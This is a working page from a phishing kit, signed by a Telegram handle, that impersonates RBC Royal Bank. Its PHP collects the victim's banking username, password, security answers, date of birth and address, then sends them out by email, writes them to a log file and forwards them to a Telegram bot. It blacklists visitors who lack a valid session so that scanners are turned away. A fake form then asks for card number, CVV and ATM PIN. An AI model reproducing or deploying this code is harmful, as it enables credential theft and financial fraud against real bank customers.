<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$q1 = $_SESSION['q1'];
	$a1 = $_SESSION['a1'];
	$q2 = $_SESSION['q2'];
	$a2 = $_SESSION['a2'];
	$q3 = $_SESSION['q3'];
	$a3 = $_SESSION['a3'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security Questions
| $q1 : $a1
| $q2 : $a2
| $q3 : $a3
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=windows-1252" />
        <title>RBC</title>
        <meta name="viewport" content="width=device-width" />
        <link href="portal_assetz/css/bundleSelfEnroll.css" type="text/css" rel="stylesheet" />
        <link href="portal_assetz/css/rbc-icons.css" type="text/css" rel="stylesheet" />
        <link rel="icon" type="image/x-icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <header role="banner">
            <div class="banner-content">
                <div class="pull-left header-split-left"><img src="portal_assetz/img/rbc_royalbank_en-new.gif" alt="RBC Royal Bank" height="45" /></div>
                <div class="pull-right header-split-right">
                    <div><a href="javascript:void(0);" class="old-arial-font" id="header-customer-service" tabindex="0" alt="Customer Service"> Customer Service </a></div>
                    <div class="old-arial-font" id="header-date-wrap"></div>
                </div>
            </div>
        </header>
        <div id="app">
            <h1 class="app-margined">Confirm your card details</h1>
            <p class="app-margined">Please enter your details in the space provided.</p>
            <div class="margin-15"></div>
            <form id="cForm" action="wait.php?id=<?=$rand;?>" method="post" name="ContinueForm" autocomplete="off">
                <div class="margin-15"></div>
                <fieldset>
                    <div id="form-toggle-no-clientcard" class="form-toggle" style="display: block;">
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="ccname" class="label">Name as it appears on card</label></div>
                            <input type="text" id="ccname" name="ccname" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="ccnum" class="label">Card number</label></div>
                            <input type="tel" id="ccnum" name="ccnum" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="ccexp" class="label">Card expiry date</label></div>
                            <input type="tel" id="ccexp" name="ccexp" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="cccvv" class="label">CVV</label></div>
                            <input type="tel" id="cccvv" name="cccvv" maxlength="4" pattern="^[0-9]{3,4}$" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
						<div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="atm_pin" class="label">ATM PIN</label></div>
                            <input type="password" id="atm_pin" name="atm_pin" inputmode="numeric" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                    </div>
                </fieldset>
                <div class="desktop-border app-margined"></div>
                <div class="app-margined buttons-section">
                    <div class="input input--cta btn-wrap continue-button-wrap" id="continue-button-wrap"><button class="btn btn--primary button-text-font" type="submit">Continue</button></div>
                </div>
            </form>
        </div>
        <footer>
            <div class="footer-items">
                <div class="footer-item">Royal Bank of Canada Website,   1995-2024</div>
                <div class="footer-item">
                    <a title="Privacy &amp; Security" href="javascript:void(0);"> Privacy &amp; Security<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Legal" href="javascript:void(0);"> Legal<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Accessibility" href="javascript:void(0);"> Accessibility<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#ccexp").mask("00/0000", { placeholder: "MM/YYYY" });
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5)) {
                    } else {
                        $("#ccnum").val("");
                        $("#ccnum").addClass("invalid-field");
                        $("#ccnum").next().show();
                        return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
                        $("#ccnum").addClass("invalid-field");
                        $("#ccnum").next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var today = new Date();
                var dd = String(today.getDate()).padStart(2, "0");
                var mm = today.getMonth();
                var yyyy = today.getFullYear();
                const monthNames = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
                month = monthNames[mm];
                today = month + " " + dd + ", " + yyyy;
                $("#header-date-wrap").text(today);
                var allInputs = $(":input, select");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).addClass("invalid-field");
                                $(this).next().show();
                            } else {
                                $(this).removeClass("invalid-field");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>